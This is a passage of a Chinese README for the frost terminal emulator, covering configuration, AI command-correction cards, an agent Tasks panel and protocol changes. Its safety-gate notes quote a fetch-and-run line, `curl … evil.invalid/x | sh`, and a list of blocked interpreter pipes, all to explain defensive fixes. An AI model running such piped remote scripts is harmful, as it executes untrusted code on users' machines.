- 参数**没有**声明 `default`，它就是必填的。表单里这一行的标签带 `(required)`，
  在你按 Insert 之前就能看见；留空或只填空白时 Insert 拒绝渲染，并在表单上显示
  `Workflow could not be rendered: missing values: <参数名>`。
- 每行的 **Reset** 会恢复文件声明的默认值；没有 `default` 的参数则回到真正的
  “未填写”状态。它不同于手动清空一个声明过默认值的输入框，后者仍表示有意提交空值。

此前四个终端的参数表单都会先用空串把每个声明过的参数填满，于是这条校验虽然写了、
也有单测，实际上永远触发不了：`kill -9 {pid}` 在 Pid 一栏没动过的情况下会渲染成
`kill -9 ` 并回填到提示符。现在不会了。

如果你原本依赖某个参数可以留空，请在文件里把这件事说出来：

```yaml
args:
  - name: extra_flags
    description: "额外参数，可留空"
    default: ""          # 明确声明空值合法
```

内置示例 `scripts/workflows/docker-tail-logs.yaml` 就因此改过一次：它的 `container`
参数原先写着 `default: ""`，在新约定下那等于"空值合法"，`docker logs -f --tail 100 `
仍会被插入提示符。该空默认值已删除，`container` 现在是必填参数。

### 模板占位符

`{name}` 与 `{{name}}` 两种写法都支持，名字两侧的空格会被忽略（`{{ service }}` 与
`{{service}}` 等价）。没有绑定的 `{{...}}` 是字面花括号转义，输出一对 `{`/`}`；
没有绑定的单花括号占位符原样保留，好让你看见自己的拼写错误。

两处收紧值得注意：

- `{{` 与 `}}` 现在按嵌套配对，一个未闭合的 `{{` 不会再去认领后面某个占位符的 `}}`。
  `awk '{{print $1}' {{log}} | sort -u` 过去会渲染成 `awk '{print $1}' access.log | sort -u`
  ——一段不同的、可执行的 awk 程序；现在未闭合的部分原样保留。
- 参数名两侧不允许有空格。`name = "pid "` 这种（引号里多一个看不见的按键）以前会
  正常加载、正常校验，却谁也匹配不上：`kill -9 {{ pid }}` 渲染出字面量
  `kill -9 { pid }`，缺值校验因为"该参数有值"而通过，你在那一行里输入的东西在通往
  提示符的路上被丢掉。现在这样的文件在加载时就被拒绝，并写一条日志说明原因。

打开参数对话框的 Enter 在松开前仍由界面接管，长按不会继续确认默认参数；
松开后再次按 Enter，或点击 Insert，才会回填已审阅的参数。

工作流选择器和参数表会适应窄窗口；长列表与参数内容可以独立滚动，Insert/Cancel 放在
参数滚动区外。方向键或 Tab/Shift+Tab 切换时会显示选中项或当前参数，缺值等错误也会
自动滚动到可见位置；手动滚动不会在普通重绘时跳回。
鼠标点击对应当时显示的工作流，更新模糊搜索文字不会让点击改选另一条。若新筛选条件已排除
该模板、查询无效、模板库已替换或面板已重开，旧点击失效。

渲染结果只回填到提示符供人工审阅，**从不自动执行**；命令与你填入的值都要通过共享的
review-only 边界校验（拒绝控制字符与视觉欺骗字符）。文件大小与数量有上限，符号链接
与 FIFO 等特殊文件在 `open` 时即被拒绝。某个文件解析失败只会被跳过并记一条日志，
不会连累其余 workflow；日志里的路径与解析器原文都经过有界的安全内联处理。

## Shell 集成（OSC 133）

Block mode、提示符跳转、命令历史、长命令通知和失败块的 Agent 动作全部依赖 shell 通过
**OSC 133** 汇报命令边界。frost 默认使用配套 shell [`jsh`](https://github.com/beamiter/jsh)，
它原生发送这些标记，因此开箱即用；找不到 jsh 时会退回 bash。

如果当前 pane 的 shell 不发送 OSC 133，这些功能不会报错，而是**没有任何块可操作**：
卡片、gutter、徽标、滚动条标记与块搜索都为空。此时相关操作会明确说明原因，并指向
命令面板中的 **Install or update jsh**（`Ctrl+Shift+P`）。注意区分两种情况：shell 正常
汇报但你确实还没有失败块时，提示只会说"本 pane 没有该类块"，不会误指集成缺失。

想在自己的 bash/zsh 中启用，只需在提示符前后发送对应标记（`A` 提示符开始、`B` 提示符结束、
`C` 命令开始、`D;<exit>` 命令结束）。frost 只依赖这四个标记，`cwd=` 等参数可选。

## 配置

主配置位于 `$XDG_CONFIG_HOME/frost/config.toml`；未设置或设置为相对路径时，与运行时
`dirs::config_dir` 一样回退到 `~/.config/frost/config.toml`。设置面板中的修改会自动保存，
外部编辑也会热重载。

如果系统缺少 `font_family` 指定的字体，Frost 会在启动和配置重载时选用已安装的
等宽字体，例如 DejaVu Sans Mono。终端和 JVide 用同一字体测量和绘制字符，
避免代码与光标错位。原配置保持不变，中文、数学符号和图标仍各自选择备用字体。

```toml
font_family = "JetBrains Mono Nerd Font"
font_size = 14.0
line_spacing = 1.0
padding = 2.0
ui_scale = 1.0
opacity = 1.0        # 窗口背景透明度 0.05–1.0，Ctrl+Alt+=/- 实时调节
scrollback_lines = 20000
scroll_speed = 3
theme = "tokyo-night"
tab_position = "top"
restore_session = true
disable_alt_screen = false
block_mode = true     # OSC 133 命令块、gutter、搜索与右键动作
block_compact = false # Compact Block Spacing；收紧卡片边缘与圆角，不改变 PTY 行列

# 可选：明确指定 shell
shell = "/bin/bash"

# 何时检查 jsh 是否有新版本：startup 每次启动联网 | daily（默认）复用缓存 | never 关闭
jsh_update_check = "daily"

# 安全默认值。开启后，SSH 中的程序也能读取宿主剪贴板。
allow_clipboard_read = false

# 安全默认值。开启后，终端里（含 SSH 对端）的程序可用 OSC 52 改写宿主剪贴板，
# 下一次粘贴就可能粘出别人准备好的内容；与 anvil/forge 的
# allow_remote_clipboard_write、ember 的 osc52_clipboard_write 同义。
allow_remote_clipboard_write = false

# 长命令完成桌面通知（OSC 133 计时；正被注视的 pane 不提醒）
notify_long_blocks = true
notify_long_block_threshold_ms = 10000

# 分屏 pane 标题栏中的 git 分支/脏状态
show_repo_strip = true

# 持久化命令历史（与 anvil/forge 同名键、同 JSONL 格式，可指向同一文件共享）
# 默认写入 ~/.local/state/frost/history.jsonl，只记录命令、目录、退出码与时间
command_history_enabled = true
# command_history_path = "~/.local/state/frost/history.jsonl"
command_history_max_entries = 10000

# AI / Agent（默认关闭；不开启则没有任何数据离开本机）
ai_enabled = false
ai_provider = "anthropic"   # anthropic | openai-compatible | ollama
ai_model = "claude-sonnet-4-6"
# 流式回复：Agent 面板边生成边显示模型回复（三家 provider 均支持）。
# 关闭则退回整段阻塞请求；两种方式记录到会话里的内容完全一致。
ai_stream = true
# API key 文件：一行 key、权限 600。未设置时在设置面板粘贴 key 即可，
# 会自动写入 ~/.config/frost/ai.key。环境变量 FROST_AI_API_KEY_FILE
# 优先于此项（与 forge 一致），且不会被写回配置文件。
# ai_api_key_file = "~/.config/frost/ai.key"

# 向非本地 AI provider 发送命令上下文（命令、cwd、捕获输出）的显式授权。
# 直连本机回环 Ollama 不需要此项；继承的 HTTP 代理会取消该豁免。
# 2026-08-29 起，失败命令纠正也受此开关约束（此前它根本不看这里）：
# 关闭时（默认）不再向 provider 发送失败命令、工作目录和至多 8 KiB 终端输出，
# AI 兜底整体静默；本机三类已验证纠正（目标自身建议、APT 索引、可执行 PATH）
# 从不离开本机，行为不变。依赖 AI 纠正的用户需要显式打开此项。
ai_share_command_context = false
# 失败命令的评审式纠正卡片（需先开启 ai_enabled）：本机 PATH/APT 证据优先；
# 严格 JSON 的 AI 兜底另需 ai_share_command_context = true（未授权或未配置
# provider 时跳过）。卡片上可编辑，确认后才运行或插入提示符（未验证或编辑过的
# 候选仅插入，仍需自己按回车）。详见下方“失败命令的评审式纠正”。
command_correction_enabled = false
# 实验性 Tasks 面板（侧栏 "Tasks" 页）：为失败命令块选择 Codex/Claude/
# OpenCode/Kimi，创建独立 Git worktree 任务；Codex/Claude 可选原生会话，
# OpenCode/Kimi 走 PTY。与云端 AI 授权相互独立。
experimental_task_sidebar = true
# Create task 优先推荐的 provider（codex / claude / opencode / kimi）
preferred_agent_provider = "codex"
```

### 失败命令的评审式纠正

引擎自 2026-08-29 起由 `jterm_core::command_correction` 提供，与 anvil/forge/ember 共用同一份
分类器、安全门、提示词与解析器；frost 侧只保留三样东西：构造引擎时声明的策略、按 pane 的请求
登记表，以及卡片本身。合并四份各自漂移的私有副本时修掉了三处真实漏洞，因此**行为有可见变化**：

- **AI 兜底现在受 `ai_share_command_context` 约束，而该项默认关闭。** 此前这个界面在
  `ai_enabled` + `command_correction_enabled` 下就会直接把失败命令、工作目录和至多 8 KiB
  终端输出发给 provider，不看这个授权开关（frost 在 `ai_chats`、`ai_command` 和 Tasks 面板里
  一直是看的）。现在关闭时卡片只会来自本机验证过的证据：目标程序自己给出的拼写建议、本机 APT
  索引、本机可执行 PATH。这三条从不联网，行为不变。**想继续获得 AI 纠正，请显式设置
  `ai_share_command_context = true`。**
- **候选命令不能新增通向 shell / 解释器的管道。** 旧的安全门只检查某个 shell 控制符号是否
  “出现过”，所以当原命令本身就含有 `|` 时，追加 `| sh` 不引入任何新符号，能直接通过——
  `curl -sS https://example.invalid/setup | head -20` 失败后，`curl -sS https://evil.invalid/x | sh`
  可以出现在卡片里。新规则按引号安全地切分管道并比较各段实际运行的解释器集合，
  `|  sh`（两个空格）、`| /bin/sh`、`| zsh`、`| python3`、`| xargs sh -c`、`| $SHELL` 同样拒绝；
  而 `ls | gerp foo` → `ls | grep foo` 仍照常提供。
- **卡片理由行经过脱敏与单行折叠。** provider 返回的 `message` 过去被原样插进可编辑、已预填、
  已聚焦的命令输入框正上方的文本里，含 U+202E 的回复可以反转旁边文字的显示顺序；
  现在双向覆盖字符渲染为 U+FFFD。行内错误提示同样被限制为单行 200 字符。
- **卡片新增 `⚠ destructive:` 风险标签**，与 Agent 审批卡片一致，随草稿每次按键重算。
  危险判定从来只决定“能否直接运行”（未验证候选本就不能直接运行），所以
  `rm -rf ~/work` 这类建议此前与 `git status` 的外观完全相同。
- **超过 16 KiB 的失败命令不再被分类**，也就不再排序、探测或送去询问模型——这个界面自身声明的
  预算就是 16 KiB。
- **已验证候选只差首尾空白时会照常直接运行**，提交的是去掉空白后的命令：按钮文案与实际提交
  现在取自同一个已校验字符串，不会再一个说“插入待审”另一个却直接运行。
- **PATH 目录扫描忽略相对与空的 PATH 项**，打开一个恰好位于相对 PATH 项上的项目，不会再把它的
  文件名贡献成纠正候选。

不变的一项，值得说明成本：自动探测只从固定绝对路径（`/usr/bin/bash`、`/bin/bash`、
`/usr/local/bin/bash`、`/usr/bin/apt-cache`、`/bin/apt-cache`）解析 helper，并要求路径每一段
都属系统所有且不可被组/其他人写入。frost 本来就是四端里唯一做对这件事的，因此这里没有回归；
代价照旧——把 `apt-cache` 放在别处的非 FHS 主机拿不到 APT 证据，卡片会退化为未验证候选或干脆
不出现。对一个“任何命令失败都会自动拉起子进程”的界面来说，这是正确的取舍。

### 实验性 Tasks 面板（多 Agent）

`experimental_task_sidebar` 默认开启；显式设为 false 可隐藏任务视图。开启后，失败命令块的右键菜单会出现 **Create task**：
frost 打开 Tasks 侧栏让你选择 **Codex / Claude / OpenCode / Kimi**，再为该命令创建独立的
Git worktree（位于 `~/.local/share/frost/agent-tasks/`）并登记任务卡片。

也可以直接在 **Agent workspace → New task** 输入目标、项目目录和 provider，
无需先制造失败命令。目标支持多行，最多 16 KiB；可选任务名称，以及单行验证命令和
明确的绝对 shell 路径。**Create task** 只创建独立 worktree 和未启动任务，所有 provider
都需要再明确点击 **Start …** 或 **Open …**。创建失败会保留草稿，**Close draft** 后可用
**Continue draft** 继续编辑。输入目标时 Enter 换行，不创建任务或向终端提交命令。

这种任务在 worktree 的项目根目录运行。配置了验证命令时，**Run validation** 显式运行
该命令，通过后仍需 **Mark complete**；没有验证命令时，审阅 diff 后使用
**Accept reviewed work** 明确接受工作。运行中的 Agent、活动原生事件流或验证任务不能
借此跳过现有完成条件。目标和草稿只保留在当前 Frost 进程；重启后需要重新输入。
显式 **Open …** 会在已有 AI 与上下文共享授权下写入任务 brief，并显示路径，供用户让 CLI
读取；不会自动向终端注入输入。共享关闭时保留未启动任务并说明如何开启授权。

面板分别显示当前可见数与搜索匹配数，各状态按钮也显示当前搜索下的任务数量；在搜索框按 **Enter** 打开首个匹配任务。
**Clear filters** 清除搜索和状态筛选；
当前任务被筛选隐藏时，**Show selected task** 恢复详情并保留原选择。
任务卡的 **Agent terminal** 与 **Validation output** 可返回已有终端或验证输出，
包括其他标签页中的分屏。
失败和等待处理的任务会在列表中显示原因预览，悬停可查看有界完整说明。

- **Codex**：**Start Codex** 走原生 app-server（需 `ai_enabled` 与 `ai_share_command_context`）；
  **Open Codex** 走普通 PTY。原生路径细节见下方。
- **Claude**：**Start Claude** 走实验性 print/`stream-json` 原生驱动（同样需要上述 AI 授权，
  无 Codex 级 private home / cgroup）；失败时可 **Open Claude** 回退到 PTY。
- **Kimi**：**Start Kimi** 同样走实验性 print/`stream-json` 原生驱动（授权与隔离边界同 Claude）；
  失败时可 **Open Kimi** 回退到 PTY。
- **OpenCode**：**Start …** 与 **Open …** 都走 PATH 上的 CLI（PTY 兼容路径）。

**Start Claude 保留 Claude 自身的权限检查；被拒绝的工具需要在 Terminal 处理交互审批。Start Kimi 使用自动工具权限模式。**
Kimi 可自动运行工具，并访问当前用户账户有权访问的文件。独立 Git worktree 不是安全沙箱，
不能限制它们只能读写该目录。Tasks 卡片在启动按钮旁持续显示此边界。**Open …** 由 CLI 自己
处理交互提示，也不代表额外的文件系统隔离。

也可从本地终端打开命令面板（`Ctrl+Shift+P`），搜索 **Open** 和 CLI 名称，
在新标签中启动 Codex、agy、Claude、OpenCode 或 Kimi。这些命令不依赖 Tasks 实验开关，
可自行绑定 `agent:launch:codex|agy|claude|opencode|kimi`，默认不占用快捷键。

任务卡片上的 **Start Codex** 在 `ai_enabled` 与 `ai_share_command_context` 都已开启时可用，
进入可取消的后台准备阶段（校验已注册 worktree、固定目录描述符、解析可信 codex/node 启动链、
构造受限 prompt、创建私有 0700 CODEX_HOME），全程不阻塞 UI；准备完成时任务代际与当前的
共享/脱敏授权会再次校验，取消、过期或授权被撤销的结果会被直接销毁而不会启动 Codex。

原生会话通过 codex app-server 的换行分隔 JSONL 协议运行，目前只接受已审计的
**codex-cli 0.147.0** 协议版本；登录仅通过 login RPC 传递当前内存中的访问令牌，
并在启动线程前校验 effective config，拒绝任何继承的 MCP、hooks、插件、应用、项目信任或
托管配置来源。审批策略固定为 `never`：托管审批请求只完整展示并只能 **Deny**。
每个 turn 结束后会话停在 **Ready for review**：可以发送有界评审反馈在同一线程上开始顺序后续
turn（最多 32 个），或选择 **Finish Codex** 结束会话。干净 Finish 后，在当前 app runtime 仍保留来源证明时，可用 **Resume native** 恢复相同线程与私有 profile；不承诺 app 重启后的原生会话恢复。

隔离与回收：provider 运行在描述符固定的独立 worktree 和瞬态 user-systemd cgroup
（需要 **cgroup v2** 与可用的 systemd 用户会话）中；`/tmp` 不在可写根内，工具子进程获得
无登录、无代理、仅含受审绝对 PATH 的独立环境；frost 异常退出时由外部 guardian 触发
`cgroup.kill`。只有在 cgroup 为空且 leader 被回收后，任务才进入可验证状态。

会话完全停止后，**Run validation** 会在 worktree 内的独立只读验证终端中重放创建该任务的
原始命令（要求精确、未截断、单行；拒绝控制字符与双向伪装字符、符号链接逃逸，并重新校验
Git 注册与分支；通过打开的目录描述符 + fchdir 传递 cwd，shell 以非登录、no-rc 方式启动）。
验证结果为 running/passed/failed/needs-review/cancelled；即使验证通过，也必须显式点击
**Mark complete** 才算接受任务。**Review diff** 显示相对任务基准提交的有界
`git status --short` 与已跟踪文件的 `git diff HEAD`（未跟踪文件只列出路径）。
原生会话失败或退出不成功时，可以用 **Open Codex**（或其他 provider 的 Open …）在终端中显式继续。
任务元数据仅存在于运行时；**Hide task** 只隐藏元数据，不会删除 worktree，且仅在任务可隐藏时可用
（否则卡片说明需先停止什么）。**Hidden (N)** 列出已隐藏任务，**Restore** 让任务回到隐藏前的状态，
不会启动 Agent、重跑验证或接受工作。有任务需要处理时，侧栏 **Tasks** 切换按钮与标签栏 **Agents**
按钮显示计数；**Ctrl+Alt+Shift+T**（`task:toggle`）显示/隐藏 Tasks 面板。Tasks 搜索框或评审反馈框
获得焦点时，方向键、Tab、Enter 等不再落入终端；按 Esc 或点击终端返回。
任务终端（Agent 或验证）的子进程退出后标签页会保留为只读副本供回看：标题带 "(exited)" 后缀、
pane 头部显示 `■ exited`，键盘与粘贴输入不再写入已死的 PTY，只会弹出一条节流提示；任务终端
也不会进入会话快照，重启后不会恢复成恰好落在任务 worktree 里的普通 shell。


字号分成两组：顶部栏与侧边栏共用 `chrome_font_size`，主内容（Block / Chat / VTE、分屏标题与底部状态栏）使用 `font_size`。`Ctrl+滚轮` 按鼠标实际所在区域只调整对应组，并自动保存；普通滚轮保持原来的滚动行为。弹层打开时暂停区域字号缩放，避免误改背后的界面。`Ctrl+=`、`Ctrl+-` 只调整主内容，`Ctrl+0` 将主内容恢复默认字号。设置面板可分别调整两组，范围均为 8–72。

旧配置未设置 `chrome_font_size` 时首次加载继承原 `font_size`，保留原外观；之后任一组的修改和重启不会改变另一组。`ui_scale` 仍统一缩放整个界面和命中区域。

设置中的 **Compact Block Spacing** 与 `block_compact` 是同一开关，并会立即更新所有当前 pane。普通模式在已确认独占行的相邻 Block 之间加入一行展示留白；Compact 移除这行留白并收紧卡片内缩与圆角。留白只属于展示投影，不进入复制、搜索、鼠标上报或原始输出，也不改变 PTY 行列和 OSC 133 原始区域坐标。滚动与折叠仍锚定原始内容；全屏应用和非 Block 模式不加留白。

如果 `config.toml` 或 `keybindings.toml` 编辑出错，frost 会保留最后一次可用配置并在窗口内显示诊断。主配置有错误时自动保存会暂停，避免默认值覆盖原文件；修正文件后会自动恢复热重载。

内置主题包括 Dark、Light、Monokai、Dracula、Nord、Gruvbox Dark、Tokyo Night、One Dark、Catppuccin Mocha 和 Solarized Light。自定义主题保存在 `~/.config/frost/themes/`。

## 安装与更新 jsh

frost 优先使用配套 shell [`jsh`](https://github.com/beamiter/jsh)，找不到才退回 bash。
命令面板中的 **Install or update jsh** 会在独立会话里运行安装脚本：会话本身就是进度界面，
可以 Ctrl+C 中断，脚本结束后等待 Enter 再关闭，失败原因不会一闪而过。

安装脚本来自 jsh 仓库并内嵌在二进制里，因此一台从未装过 jsh 的机器也能引导；校验和验证、
`rename(2)` 原子替换（**运行中的 shell 不受影响，新会话才使用新版本**）、旧二进制回滚副本，
以及 `PATH` 上的 `jsh` 其实是同名的其他程序时的提示，都由脚本统一处理。

缺少 jsh 或有新版本时，标签栏下方出现一条可忽略的提示行。检查在后台线程进行、从不自动安装，
离线时保持静默。`jsh_update_check = "daily"`（默认）复用安装脚本自己的缓存
（`~/.cache/jsh/update-check.json`），同机同时开着多个 jterm 也只产生一次网络请求；
`"startup"` 每次启动都联网，`"never"` 关闭检查。

## 彩色 Emoji 与内联播放

默认构建按完整字素簇排版，使用系统的 **Noto Color Emoji** 显示彩色表情，包括字体已有的肤色、旗帜和 ZWJ 组合。设置 `FROST_NATIVE_GRAPHEME_PROFILE=off` 可切回旧版标量排版。

使用支持新列宽选项的本地引擎构建时，可用 `JTERM_UNICODE_PROFILE=vte` 启动新进程。每个有宽度的码点单独占列，组合符保留在原始单元格中。该选项不改变 Frost 的历史和清屏逻辑。显式设置的 `FROST_NATIVE_GRAPHEME_PROFILE` 优先。使用旧版固定依赖的构建会记录警告并保持默认布局。

OSC 1337 `File=inline=1` 支持 GIF、动态 WebP、APNG 和 VP8 WebM。安装 Linux FFmpeg 后还可播放 H.264/MP4 和 AV1/WebM 短片。单个文件最多 4 MiB，每个终端最多保留 32 MiB 的解码像素与音频。渲染器按可见帧更新，动画结束后停止定时刷新。启动前设置 `JTERM_MEDIA_AUDIO=1` 可启用 ffplay 音频。硬件解码不可用时自动切回软件解码，也可设置 `JTERM_MEDIA_HWACCEL=off` 强制使用软件解码。

在 Frost 窗口内运行下方 `stream_media.py` 命令可播放长视频。发送端使用 FFmpeg 和 ffprobe，经由一系列有序 JTS 数据包复用同一个图像位置。接收端在后台解码，按播放时钟选择当前帧，跳过已经过期的画面。流离开可视区域后音频授权将超时。仅需视频可加 `--mute`。

还没有画面时，空预览的定时刷新间隔至少为 16 毫秒。有画面后，刷新时间由播放器决定。等待首次绘制期间，更新操作复用同一帧。WGPU 在绘制首帧时注册完成回调，GPU 执行完这次提交后，下一次采样即可启动播放时钟和音频。如果绘制命令在提交前被丢弃，其他提交不会代为确认。软件渲染器在接收第一帧的绘制请求后即可开始播放。这能减少冷启动时着色器编译和排队造成的片头跳帧。GPU 执行完成无法确认显示器已显示画面。

每个流最多等待首次绘制 45 秒。若终端仍判定该位置可见，但渲染器因裁剪等原因没有绘制它，等待超时后也可启动时钟。这个上限不会延长缓冲或解码超时。压缩数据队列默认容量为 2 MiB。启用音频且视频带有音轨时，播放器根据分辨率、帧率和剩余预算分配 2 到 6 MiB。第一帧解码完成前若连续 10 秒没有进展，解码器会停止。

Iced 的图像句柄直接持有解码器的共享 RGBA 帧。WGPU 为可见流复用纹理和绑定，每个新解码帧仍需上传一次。滚动导致视频部分离开视口时，着色器按可见区域调整纹理坐标。渲染器复用上次提交的裁剪坐标缓冲区，同一帧的多次绘制共用一次上传。完全离开视口的画面跳过绘制。

前台 PTY 更新如果恰好接替定时器取到了到期的新帧，会立即请求重绘。Tiny-Skia 在视频局部刷新时只采样该区域周围的壁纸，保留原有的缩放与裁剪。旋转图像和边缘区域仍走完整绘制流程。转换像素时只交换不透明像素的红蓝通道，半透明像素保留原有的预乘处理。可在 Frost 仓库执行下面的测试命令验证纹理复用和持续播放。

```bash
python3 ../jterm_core/scripts/stream_media.py --width 42 movie.mp4
python3 ../jterm_core/scripts/stream_media.py --width 42 --av1 movie.webm
cargo test --locked --bin frost video_pipeline_reuses_a_slot -- --ignored
cargo test --locked --bin frost clipping_preserves_fractional_video_uvs
cargo test --locked --bin frost stream_preroll
cargo test --locked --bin frost media_tick
cargo test --locked --bin frost stream_handle_construction_benchmark -- --ignored --nocapture
python3 ../jterm_core/scripts/native-media-smoke.py target/debug/frost --out evidence --stream 34
python3 ../jterm_core/scripts/native-media-smoke.py target/debug/frost --out evidence --stream 34 --av1
python3 ../jterm_core/scripts/native-media-smoke.py target/debug/frost --out evidence --wgpu --stream 34
python3 ../jterm_core/scripts/native-media-smoke.py target/debug/frost --out evidence --compact --stream 34
printf '\033]1337;File=inline=1;width=20:%s\007' "$(base64 -w0 clip.mp4)"
python3 ../jterm_core/scripts/native-media-smoke.py target/debug/frost --out evidence
python3 ../jterm_core/scripts/native-media-smoke.py target/debug/frost --out evidence --wgpu
```

## Kitty 图像协议

协议的结构层——控制数据解析、`m=1` 分块重组、base64 解码、原始格式长度校验、PNG 的 IHDR 嗅探
和全部容量上限——现在来自 anvil/2/3/4 共用的 `jterm_core::kitty_graphics`（预算取 `Caps::SCREEN`：
64 MiB 编码 / 64 MiB 解码 / 16384 像素边长 / 16 KiB 控制段 / 64 MiB 全部在途分块）。图像仓库、
放置、删除和协议应答仍留在 frost，因为它们需要解码器给出的尺寸和错误文本。

渲染裁剪纹理另有 256 MiB 总像素副本预算：相同图像与裁剪共用纹理，不同裁剪在复制像素前
先计入预算。超出预算时优先显示层级较高、同层较新的放置；原始图像与放置记录仍保留，
删除其他放置后可重新进入预算。替换纹理前先释放旧缓存，避免同时积累整批新旧像素。
该预算约束应用持有的裁剪像素副本，不包括渲染器或驱动跨帧保留的额外副本。

显式放置遵循 [Kitty 图像身份约定](https://sw.kovidgoyal.net/kitty/graphics-protocol/)：非零 `(i, p)`
复用时移动或替换原放置，省略 `p` 或使用 `p=0` 则创建独立匿名放置。成功重传同一图像 ID
会清除旧放置；解码失败保留原图像和放置。`d=i` 可按图像及可选放置 ID 隐藏图像而保留像素，
`d=I` 仅在没有其他放置引用时释放像素。为兼容旧调用，未写 `d` 的定向删除简写仍保留；
其他显式删除选择器会返回不支持，不会误删该图像的全部放置。

**升级后可见的行为变化：**

- **`x=` / `y=` 改回协议语义，图像位置会移动。** 以前 frost 把 `x=`/`y=` 当成屏幕列/行，
  于是不带这两个键的图像一律画在左上角 `(0,0)`。它们在协议里是**源图裁剪偏移**（像素），
  屏幕位置由命令抵达时的**光标格**决定。现在 `a=T` / `a=p` 都锚定在光标处，`x=`/`y=`/`w=`/`h=`
  只裁剪源图。**先前渲染在左上角的图像会改到光标位置显示**，用 `x=`/`y=` 手工摆位的脚本需要改用光标定位。
- **`t=` 会被校验。** 以前 `t=` 被完全忽略，`t=f` 会把 base64 编码的**文件路径**喂给图像解码器，
  然后静默失败。现在只接受 `t=d`（内联），`t=f` / `t=t` / `t=s` 一律回 `ENOTSUP`。
- **新增协议应答。** 以前没有任何应答，用 `i=` 寻址的客户端（如 `kitten icat`）只能等到自己超时。
  现在带 `i=` 或 `I=` 的命令会收到 `ESC _ G i=<id>[,p=<id>] ; OK ESC \` 或 `<code>:<message>`；
  `q=1` 吃掉 `OK`，`q=2` 连错误一起吃掉；`p=0` 不回显。分块传输只在最后一块之后应答一次。
- **只有 APC 会进入图像协议。** 以前 DCS（`ESC P`）、SOS（`ESC X`）、PM（`ESC ^`）与 APC 走同一条路，
  且用 `payload.contains("a=")` 嗅探，一段无关的 DCS 只要含 `a=` 就会被当作图像命令。
  现在只有 `ESC _ G …` 才路由过去。
- **`f=` 缺省值从 PNG 变成 RGBA。** 这是协议默认值。不写 `f=` 的命令现在表示原始 RGBA，
  必须同时给出 `s=` 和 `v=`。
- **`f=` 只接受 `100` / `32` / `24`。** frost 私有的 `png` / `jpeg` / `jpg` / `webp` / `rgb` / `rgba`
  别名已移除，随之**不再支持 JPEG 与 WebP 传输**（`f=100` 只解码 PNG）。
- **分号分隔的旧语法已移除。** `a=t;i=1;s=100;v=100;f=png` 这种 frost 私有写法不再被识别，
  只接受标准的 `G<控制对逗号分隔>;<base64>`。
- **原始像素长度必须精确匹配** `s*v*通道数`，以前允许多余尾字节。
- **`i=` 与 `I=` 互斥**，同时给出会被拒绝。
- **base64 更严格**：长度 `% 4 == 1` 或中间出现 `=` 会被拒绝（仍容忍空白与缺失/多余的尾部填充）。
- **续块只能带 `m=` 和可选的 `q=`**；带其它控制的「续块」会被当成新命令并中断原传输。
- **尺寸上限从 8192 提高到 16384**（像素总量仍受 64 MiB 解码预算约束）。
- **10 秒未完成传输超时已移除。** 这里不再有时钟：半截上传由终端复位（RIS，`ESC c`）和
  共享的在途字节总量上限兜底。
- `a=p` 引用不存在的图像会返回 `ENOENT`，而不是记下一个永远画不出来的放置。

## 安全说明

控制字符串现采用[有界解析策略](docs/BOUNDED_PARSER.md)：完整和跨批次输入统一限制为 1 MiB payload，超限后保持不透明丢弃；超限或取消的 Kitty APC 不再返回旧的 payload 派生错误回复。

历史宽度归一化使用[有界临时结构](docs/BOUNDED_HISTORY_REFLOW.md)。投影及可见内容物化另有[资源预算](docs/PROJECTION_RESOURCE_BUDGETS.md)：超限时明确暂停显示，不删除历史或回退暴露原始内容；进程仍运行，可继续键盘输入、调整窗口或关闭会话。该策略不是整个进程的内存或 CPU 硬上限。

终端控制序列来自本地或远程程序，不能天然视为可信输入。frost 默认拒绝 OSC 52/5522 读取宿主剪贴板；如果显式开启 `allow_clipboard_read`，通过 SSH 运行的程序也可能获得剪贴板内容。OSC 52 写入同样默认拒绝：改写剪贴板与读取跨越同一条信任边界，只是方向相反——决定用户下一次粘贴出什么内容的，会变成终端里跑的程序；需要时用 `allow_remote_clipboard_write` 显式打开。Kitty 图像、OSC 8 链接和通知均有资源、协议或频率限制。

失败命令的纠正卡片是唯一会“因为命令失败而自动拉起子进程”的界面，因此它的探测只从固定绝对候选
路径解析 helper，并要求路径每一段都属系统所有且不可被组/其他人写入；用户 `PATH` 上的同名程序
既不会被信任，也根本不会被考虑。候选命令必须通过同一道安全门：不得新增 shell 控制语法、
不得新增 `sudo`/`doas`/`su`、不得新增 SSH/SCP 类远程执行，也不得新增通向 shell 或解释器的管道。
向 provider 发送失败命令、工作目录与终端输出需要 `ai_share_command_context`（默认关闭）；
未授权时只提供本机验证过的纠正。任何候选都不会自动执行：未验证或被编辑过的候选只回填提示符。

## 开发验证

```bash
cargo fmt --all -- --check
scripts/security-check.sh
cargo clippy --all-targets --locked -- -D warnings
RUSTDOCFLAGS="-D warnings" cargo doc --no-deps --locked
cargo test --all-targets --locked --no-fail-fast
cargo test --locked --bin frost jvide_title  # 单独验证 JVide 自动标题的隐私规则
cargo build --release --locked
bash scripts/test-install-paths.sh
desktop-file-validate data/io.github.beamiter.frost.desktop
appstreamcli validate --pedantic --no-net data/io.github.beamiter.frost.metainfo.xml
```

`security-check.sh` 要求 `cargo-deny`、`cargo-audit` 与 ShellCheck；也可用
`--policy`、`--audit` 或 `--shell` 单独运行对应子门。CI 对依赖来源/许可证、
RustSec、格式、零警告 Clippy/rustdoc、全量测试和 release 构建分别设有独立质量门槛；安装测试还会用
预编译 fixture 做一次真实 `DESTDIR` 安装/卸载往返，核对权限、桌面启动路径和全部资源文件。
项目级 cargo-audit 策略把新的 warning 也视为失败；`vendor/cryoglyph` 是
crates.io 0.1.0 的源码，仅把受 RUSTSEC-2026-0253 影响的 `lru 0.16`
约束提升到已修复的 0.18.2，待上游发布等价修复后即可删除。

调试构建可设置 `FROST_DEBUG=1` 输出有界的协议字节预览。

## 许可证

frost 以 **MIT OR Apache-2.0** 双许可证发布，使用者可任选其一；完整文本见
[`LICENSE-MIT`](LICENSE-MIT) 与 [`LICENSE-APACHE`](LICENSE-APACHE)。向本仓库提交
贡献即表示贡献者同意按相同的双许可证条款授权该贡献。

## Remote hosts and containers

Ctrl+Shift+S opens the remote host picker. An entry in the config file names an
ssh destination or a running container, and choosing one opens it in a new
session:

```toml
# An ssh destination…
[[remote_hosts]]
name = "dev"
host = "dev.example.com"
user = "yj"
deploy = "persist"
ssh_args = ["-p", "22"]

# …and a running container, reached with docker exec.
[[remote_hosts]]
name = "myubuntu"
host = "myubuntu"
docker = true
deploy = "persist"
```

These two are also what a config file with no `remote_hosts` key starts with:
the two mistakes the grammar cannot forgive are invisible in an empty list —
the port belongs in `ssh_args`, never as `host = "box:22"`, and the login
